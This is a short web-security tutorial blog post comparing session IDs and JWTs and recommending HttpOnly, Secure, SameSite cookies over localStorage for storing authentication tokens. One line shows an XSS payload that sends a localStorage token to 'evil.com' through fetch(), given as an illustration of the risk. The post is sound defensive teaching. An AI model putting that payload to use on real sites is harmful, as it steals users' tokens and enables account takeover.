---
title: "Web Security 101: Part 7 - Authentication: Sessions, JWTs"
description: "Understand the differences between Session-Based authentication and JWTs, and learn the most secure ways to store authentication tokens."
image: "https://miro.medium.com/v2/resize:fit:1400/format:webp/1*Jt1u-0DSShGvBThsfwIPCA.png"
date: 2026-03-26
series: "Web Security 101"
seriesSlug: "web-security-101"
seriesPart: 7
tags: ["web", "security", "authentication", "jwt", "sessions", "cookies"]
readingTime: "5 min read"
featured: false
mediumUrl: "https://medium.com/@nithishraina0323/web-security-101-part-7-authentication-sessions-jwts-7177fb5499b1"
---

![Authentication: Sessions, JWTs](https://miro.medium.com/v2/resize:fit:1400/format:webp/1*Jt1u-0DSShGvBThsfwIPCA.png)

## The Pain Point

A user reports: _“I logged out, but when I came back later, I was still logged in.”_ Another says: _“Someone accessed my account, but I never lost my password.”_

You didn’t see any password leak. So what went wrong? To answer that, we have to look at how your app remembers people.

## 1. The Two Ways to Remember Users

When a user logs in, you need to verify them on every subsequent request. There are two main strategies:

### A. Session-Based (The “Reference” Approach)

- **How it works:** The server creates a file or database entry (the Session) and gives the user a simple ID card (`session_id=123`).
- **The check:** When user sends `123`, the server looks up the DB`123` to see who it is.
- **Pros:** Secure, easy to revoke (just delete row `123`).
- **Cons:** Hard to scale (server needs memory/DB lookup for every click).

### B. JWT (JSON Web Token) (The “Stateless” Approach)

- **How it works:** The server creates a “self-contained” badge containing user data (`{ id: 1, role: 'admin' }`). The server signs it cryptographically so it can't be faked.
- **The check:** When user sends the token, the server checks the signature math. It doesn’t need to check a database.
- **Pros:** Infinite scale (server needs no memory), great for microservices.
- **Cons:** **Hard to revoke.** If a token is stolen, it works until it expires. You can’t just “delete” it because the server didn’t save it in the first place.

## 2. The Great Storage Debate: Where Do We Put It?

This is where 90% of security vulnerabilities happen. Whether you use a Session ID or a JWT, you have to store it in the browser.

You have two options:

1.  **LocalStorage**
2.  **HttpOnly Cookies**

### JWT in LocalStorage

Most tutorials teach this:

1.  Get JWT from server.
2.  Save it: `localStorage.setItem('token', jwt)`.
3.  Send it: Add `Authorization: Bearer <token>` header to requests.

**Why this is dangerous:** **LocalStorage is accessible to ALL JavaScript.** If you have a single XSS vulnerability (from Part 3) anywhere on your site, the attacker can run:

```javascript
fetch("https://evil.com/steal?data=" + localStorage.getItem("token"));
```

They have your token. They are you.

### The Fix: HttpOnly Cookies

This is the “old school” method, but it is superior for security. You can store a **Session ID** OR a **JWT** inside a cookie.

**Why this is safer:** When you flag a cookie as `HttpOnly`, the browser hides it from JavaScript.

- **Attacker:** Runs XSS script to read cookies.
- **Browser:** “Access Denied. These are HttpOnly.”

The cookie is sent automatically with requests, but the attacker cannot steal it.

## 3. Making Cookies Bulletproof

Since we are choosing cookies (even for JWTs), we must armor them against attacks.

```http
Set-Cookie: auth_token=abc123jwt;
  HttpOnly;
  Secure;
  SameSite=Strict
```

- `**HttpOnly**`: Blocks XSS theft.
- `**Secure**`: Blocks sniffing (HTTPS only).
- `**SameSite=Strict**`: Blocks CSRF (Cross-Site Request Forgery).

## The Mystery Solved: The Stolen Account

Remember the user who got hacked without a password leak?

**How this knowledge saves you:** You were likely storing a JWT in **LocalStorage**. The attacker found a small XSS bug (maybe in a 3rd party library you used). Because the token was sitting in `localStorage`, the attacker's script grabbed it instantly. If you had stored that same JWT in an **HttpOnly Cookie**, the XSS attack would have failed to read the token, and the account would have remained safe.
